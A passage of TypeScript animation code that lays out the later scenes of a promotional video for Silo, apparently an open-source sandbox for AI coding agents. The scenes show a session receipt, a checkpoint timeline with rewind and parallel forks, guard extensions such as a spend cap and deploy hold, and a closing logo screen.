          <div id="r-rcpt" class="st-card-ok" style="padding:26px 24px;display:flex;flex-direction:column;justify-content:flex-start;gap:20px;">
            <div style="display:flex;align-items:center;gap:10px;">
              ${E.svgIcon('filetext', 22, 'var(--st-ok)')}
              <span style="font-size:23px;font-weight:600;">Receipt</span>
            </div>

            <div class="st-card" style="padding:22px 20px;display:flex;flex-direction:column;gap:16px;">
              <div style="display:flex;align-items:baseline;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Files</span>
                <span class="st-mono" style="font-size:24px;font-weight:600;">2</span>
              </div>
              <div style="display:flex;align-items:baseline;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Model calls</span>
                <span class="st-mono" style="font-size:24px;font-weight:600;">14</span>
              </div>
              <div style="display:flex;align-items:baseline;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Hosts</span>
                <span class="st-mono" style="font-size:24px;font-weight:600;">2</span>
              </div>
              <div style="display:flex;align-items:baseline;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Keys inside</span>
                <span class="st-mono" style="font-size:24px;font-weight:600;color:var(--st-ok);">0</span>
              </div>
              <div style="display:flex;align-items:baseline;justify-content:space-between;">
                <span style="font-size:19px;color:var(--st-muted);">Holds</span>
                <span class="st-mono" style="font-size:24px;font-weight:600;color:var(--st-accent-hi);">1</span>
              </div>
            </div>

            <div class="st-well" style="padding:14px 16px;font-family:var(--mono);font-size:19px;color:var(--st-muted);text-align:center;">
              Markdown · JSONL
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#r-hdr');
      const claim = root.querySelector<HTMLElement>('#r-claim');
      const rec = root.querySelector<HTMLElement>('#r-rec');
      const rows = [1, 2, 3].map((i) => root.querySelector<HTMLElement>(`#r-row${i}`));
      const op = root.querySelector<HTMLElement>('#r-op');
      const rcpt = root.querySelector<HTMLElement>('#r-rcpt');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 940, y: 540, z: 1.02 },
          { t: meta.duration, x: 978, y: 540, z: 1.0 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, 0.0, { y: 14, dur: 0.42 });
        E.reveal(rec, lt, l0 + 0.25, { y: 18, dur: 0.48 });
        rows.forEach((el, idx) => E.reveal(el, lt, l0 + 0.7 + idx * 1.0, { y: 10, dur: 0.4 }));
        // Reveal agent claim + Claims vs. facts mismatch right on "catching when it claims tests passed..."
        E.reveal(claim, lt, l0 + 5.2, { x: -20, y: 0, dur: 0.46 });
        E.reveal(op, lt, l0 + 6.6, { scale: 0.94, y: 0, dur: 0.46 });
        // Reveal clean receipt right on "and handing you a clean receipt"
        E.reveal(rcpt, lt, l0 + 9.4, { x: 22, y: 0, dur: 0.48 });
      };
    },

    // Scene 5: TIME-TRAVEL REWIND, PARALLEL FORKS & COMPOSABLE EXTENSIONS
    scale(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="s-hdr" style="position:absolute;top:52px;left:96px;right:96px;text-align:center;">
          <h2 class="st-serif" style="font-size:58px;">Rewind, fork, <span class="st-serif-gold">add guards.</span></h2>
        </div>

        <!-- TOP: Animated Branching Timeline (Auto-checkpoints + Rewind + Parallel Forks!) -->
        <div id="s-tl" class="st-card-amber" style="position:absolute;left:96px;right:96px;top:156px;height:406px;padding:24px 32px;display:flex;flex-direction:column;justify-content:flex-start;gap:12px;">
          <div style="display:flex;align-items:center;justify-content:space-between;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('branch', 24, 'var(--st-accent-hi)')}
              <span style="font-size:25px;font-weight:600;">Checkpoints</span>
            </div>
            <span class="st-pill st-pill-amber">files + chat</span>
          </div>

          <svg width="1664" height="310" viewBox="0 0 1664 310" style="width:100%;height:auto;overflow:visible;" aria-hidden="true">
            <!-- Main healthy trunk up to ck-02 -->
            <line id="s-trunk-ok" x1="56" y1="148" x2="590" y2="148" stroke="var(--st-ok)" stroke-width="4.5" stroke-linecap="round"/>

            <!-- Red dashed dead-end branch going down-right from ck-02 -->
            <path id="s-trunk-bad" d="M 590 148 C 660 148, 695 260, 835 260" fill="none" stroke="var(--st-bad)" stroke-width="3.6" stroke-dasharray="9 7"/>

            <!-- Rewind arc curving cleanly underneath from broken state back up to ck-02 -->
            <path id="s-rw-arc" d="M 818 268 Q 630 294 586 172" fill="none" stroke="var(--st-accent)" stroke-width="4.6" stroke-linecap="round"/>
            <polyline id="s-rw-arrow" points="574,187 586,170 601,185" fill="none" stroke="var(--st-accent)" stroke-width="4.6" stroke-linecap="round" stroke-linejoin="round"/>
            <g id="s-rw-lbl">
              <rect x="556" y="256" width="152" height="42" rx="11" fill="var(--st-svg-bg)" stroke="var(--st-accent)" stroke-width="1.8"/>
              <text x="632" y="284" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19" font-weight="600">rewind</text>
            </g>

            <!-- Parallel Fork A (upper violet branch docking cleanly into fork-a card left edge) -->
            <path id="s-fork-a" d="M 590 148 C 760 148, 880 64, 1194 64" fill="none" stroke="var(--st-violet)" stroke-width="4" stroke-linecap="round"/>
            <g id="s-fork-a-card">
              <rect x="1194" y="20" width="430" height="88" rx="14" fill="var(--st-svg-violet)" stroke="var(--st-violet)" stroke-width="2"/>
              <circle cx="1194" cy="64" r="5.5" fill="var(--st-violet)"/>
              <text x="1220" y="56" fill="var(--st-violet)" font-family="IBM Plex Mono" font-size="21" font-weight="600">fork-a</text>
              <text x="1220" y="88" fill="var(--st-ink)" font-size="19">approach A</text>
            </g>

            <!-- Parallel Fork B (middle info-blue branch docking cleanly into fork-b card left edge) -->
            <path id="s-fork-b" d="M 590 148 C 760 148, 920 186, 1194 186" fill="none" stroke="var(--st-info)" stroke-width="4" stroke-linecap="round"/>
            <g id="s-fork-b-card">
              <rect x="1194" y="142" width="430" height="88" rx="14" fill="var(--st-svg-info)" stroke="var(--st-info)" stroke-width="2"/>
              <circle cx="1194" cy="186" r="5.5" fill="var(--st-info)"/>
              <text x="1220" y="178" fill="var(--st-info)" font-family="IBM Plex Mono" font-size="21" font-weight="600">fork-b</text>
              <text x="1220" y="210" fill="var(--st-ink)" font-size="19">offline check</text>
            </g>

            <!-- Timeline nodes -->
            <circle cx="86" cy="148" r="12" fill="var(--st-ok)"/>
            <text x="86" y="192" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">start</text>

            <circle cx="336" cy="148" r="12" fill="var(--st-ok)"/>
            <text x="336" y="192" text-anchor="middle" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">ck-01</text>

            <circle cx="590" cy="148" r="16" fill="var(--st-accent)" stroke="var(--st-svg-ring-stroke)" stroke-width="3.2"/>
            <text x="580" y="108" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="600">ck-02</text>

            <circle cx="835" cy="260" r="13" fill="var(--st-bad)"/>
            <text x="860" y="267" text-anchor="start" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="19">broken</text>
          </svg>
        </div>

        <!-- BOTTOM: Composable Extensions + Core Trust Rule -->
        <div id="s-ext" class="st-card" style="position:absolute;left:96px;right:96px;top:590px;height:248px;padding:24px 30px;display:flex;flex-direction:column;justify-content:flex-start;gap:18px;">
          <div style="display:flex;align-items:center;justify-content:space-between;gap:16px;">
            <div style="display:flex;align-items:center;gap:12px;">
              ${E.svgIcon('layers', 23, 'var(--st-violet)')}
              <span style="font-size:24px;font-weight:600;">Extensions</span>
            </div>
            <div style="display:flex;align-items:center;gap:10px;padding:9px 18px;border-radius:999px;background:var(--st-svg-amber);border:1.6px solid var(--st-accent);">
              ${E.svgIcon('lock', 18, 'var(--st-accent-hi)')}
              <span class="st-mono" style="font-size:19px;font-weight:600;color:var(--st-accent-hi);">TIGHTEN · NEVER LOOSEN</span>
            </div>
          </div>

          <div style="display:grid;grid-template-columns:1.18fr 0.96fr 0.96fr 1.04fr 0.86fr;gap:16px;flex:1;">
            <div id="s-e1" class="st-card-ok" style="padding:18px 20px;display:flex;flex-direction:column;justify-content:flex-start;gap:14px;">
              <div style="display:flex;justify-content:space-between;align-items:baseline;">
                <span style="font-size:21px;font-weight:600;">Spend cap</span>
                <span id="s-spend" class="st-mono" style="font-size:20px;font-weight:600;color:var(--st-ok);">$0.00</span>
              </div>
              <div style="height:10px;border-radius:999px;background:var(--st-svg-bar-track);overflow:hidden;">
                <div id="s-spend-bar" style="height:100%;width:100%;transform-origin:0 50%;transform:scaleX(0);background:linear-gradient(90deg,var(--st-ok-bright),var(--st-accent));border-radius:999px;"></div>
              </div>
              <span class="st-mono" style="font-size:18px;color:var(--st-muted);">/ $25</span>
            </div>

            <div id="s-e2" class="st-well" style="padding:18px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:14px;">
              <span style="font-size:21px;font-weight:600;">Package age</span>
              <span class="st-mono" style="font-size:24px;font-weight:600;color:var(--st-info);">7d min</span>
            </div>

            <div id="s-e3" class="st-well" style="padding:18px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:14px;">
              <span style="font-size:21px;font-weight:600;">Claims vs. facts</span>
              <span class="st-mono" style="font-size:22px;font-weight:600;color:var(--st-violet);">opinions</span>
            </div>

            <div id="s-e4" class="st-well" style="padding:18px 18px;display:flex;flex-direction:column;justify-content:flex-start;gap:14px;">
              <span style="font-size:21px;font-weight:600;">Deploy guard</span>
              <span class="st-mono" style="font-size:22px;font-weight:600;color:var(--st-accent-hi);">hold</span>
            </div>

            <div id="s-e5" style="border-radius:12px;border:2px dashed var(--st-accent-border);background:var(--st-accent-wash);padding:18px 16px;display:flex;flex-direction:column;justify-content:center;align-items:center;text-align:center;">
              <span class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-accent-hi);">+ Your own</span>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#s-hdr');
      const tl = root.querySelector<HTMLElement>('#s-tl');
      const trunkOk = root.querySelector('#s-trunk-ok');
      const rwArc = root.querySelector('#s-rw-arc');
      const rwArrow = root.querySelector('#s-rw-arrow');
      const rwLbl = root.querySelector<SVGElement>('#s-rw-lbl');
      const forkA = root.querySelector('#s-fork-a');
      const forkACard = root.querySelector<SVGElement>('#s-fork-a-card');
      const forkB = root.querySelector('#s-fork-b');
      const forkBCard = root.querySelector<SVGElement>('#s-fork-b-card');
      const ext = root.querySelector<HTMLElement>('#s-ext');
      const exts = [1, 2, 3, 4, 5].map((i) => root.querySelector<HTMLElement>(`#s-e${i}`));
      const spend = root.querySelector('#s-spend');
      const spendBar = root.querySelector<HTMLElement>('#s-spend-bar');

      return (lt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 960, y: 530, z: 1.02 },
          { t: l1, x: 960, y: 540, z: 1.0 },
          { t: meta.duration, x: 960, y: 544, z: 1.0 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(hdr, lt, 0.0, { y: 14, dur: 0.45 });
        E.reveal(tl, lt, l0, { y: 18, dur: 0.5 });
        E.setStrokeDraw(trunkOk, 560, E.P(lt, l0 + 0.3, 1.2, E.easeOutCubic));

        // Rewind arc sweeps right on "rewind a whole computer — files and conversation — in one click"
        const rwP = E.P(lt, l0 + 2.8, 1.1, E.easeOutQuint);
        E.setStrokeDraw(rwArc, 380, rwP);
        E.setOp(rwArrow, E.P(lt, l0 + 3.6, 0.28, E.easeOutQuart));
        E.reveal(rwLbl, lt, l0 + 3.1, { y: 10, dur: 0.42 });

        // Parallel forks sprout right on "Or fork it into parallel runs."
        const fA = E.P(lt, l0 + 6.6, 0.85, E.easeOutQuint);
        const fB = E.P(lt, l0 + 7.05, 0.85, E.easeOutQuint);
        E.setStrokeDraw(forkA, 640, fA);
        E.reveal(forkACard, lt, l0 + 7.15, { x: -12, y: 0, dur: 0.4 });
        E.setStrokeDraw(forkB, 640, fB);
        E.reveal(forkBCard, lt, l0 + 7.6, { x: -12, y: 0, dur: 0.4 });

        // Composable extensions pop in right on l1 ("Add spend caps, package-age checks, and your own guards...")
        E.reveal(ext, lt, l1 - 0.15, { y: 20, dur: 0.46 });
        exts.forEach((el, idx) => E.reveal(el, lt, l1 + 0.1 + idx * 0.28, { y: 14, dur: 0.4 }));
        const sp = E.P(lt, l1 + 0.2, 2.0, E.easeOutCubic);
        E.setText(spend, `$${(sp * 18.4).toFixed(2)}`);
        E.setTf(spendBar, `scaleX(${(sp * 0.736).toFixed(4)})`);
      };
    },

    // Scene 6: Silent closing visual hold — Silo mark + Free and open source
    close(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      root.innerHTML = `
        <div id="cl-wrap" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:36px;text-align:center;">
          <div id="cl-halo" style="position:absolute;width:660px;height:660px;border-radius:50%;background:radial-gradient(circle, var(--st-halo-amber), transparent 64%);pointer-events:none;"></div>

          <div style="display:flex;align-items:center;gap:28px;position:relative;z-index:2;color:var(--st-ink);">
            ${E.SILO_MARK(118, ['cl-arc1', 'cl-arc2', 'cl-arc3'])}
            <span id="cl-word" style="font-family:var(--sans);font-size:88px;font-weight:500;letter-spacing:-3.2px;color:var(--st-ink);">Silo</span>
          </div>

          <div id="cl-sub" style="margin-top:26px;font-size:28px;font-weight:500;color:var(--st-ink);position:relative;z-index:2;">
            Free and open source
          </div>

          <div id="cl-urls" style="margin-top:30px;position:relative;z-index:2;">
            <div style="display:flex;flex-direction:column;align-items:center;gap:10px;">
              <div class="st-mono" style="font-size:28px;font-weight:600;color:var(--st-accent-hi);letter-spacing:0.03em;">silo.amontlabs.com</div>
              <div class="st-mono" style="font-size:20px;color:var(--st-muted);letter-spacing:0.04em;">github.com/amontlabs/silo</div>
            </div>
          </div>
        </div>
      `;

      const wrap = root.querySelector<HTMLElement>('#cl-wrap');
      const halo = root.querySelector<HTMLElement>('#cl-halo');
      const arc1 = root.querySelector('#cl-arc1');
      const arc2 = root.querySelector('#cl-arc2');
      const arc3 = root.querySelector('#cl-arc3');
      const word = root.querySelector<HTMLElement>('#cl-word');
      const sub = root.querySelector<HTMLElement>('#cl-sub');
      const urls = root.querySelector<HTMLElement>('#cl-urls');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: 0, x: 960, y: 540, z: 1.035 },
          { t: 1.8, x: 960, y: 540, z: 1.0 },
          { t: meta.duration, x: 960, y: 540, z: 1.0 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.reveal(wrap, lt, 0.0, { y: 12, dur: 0.6 });
        E.setStrokeDraw(arc1, 220, E.P(lt, 0.12, 0.9, E.easeOutQuint));
        E.setStrokeDraw(arc2, 155, E.P(lt, 0.26, 0.85, E.easeOutQuint));
        E.setStrokeDraw(arc3, 90, E.P(lt, 0.4, 0.8, E.easeOutQuint));
        E.reveal(word, lt, 0.22, { x: 16, y: 0, dur: 0.65 });
        E.reveal(sub, lt, 0.55, { y: 14, dur: 0.6 });
        E.reveal(urls, lt, 0.85, { y: 14, dur: 0.6 });
        E.setOp(halo, E.P(lt, 0.1, 1.0, E.easeOutQuint) * (0.86 + 0.14 * Math.sin(mt * 2.1)));
      };
    },
  },
};
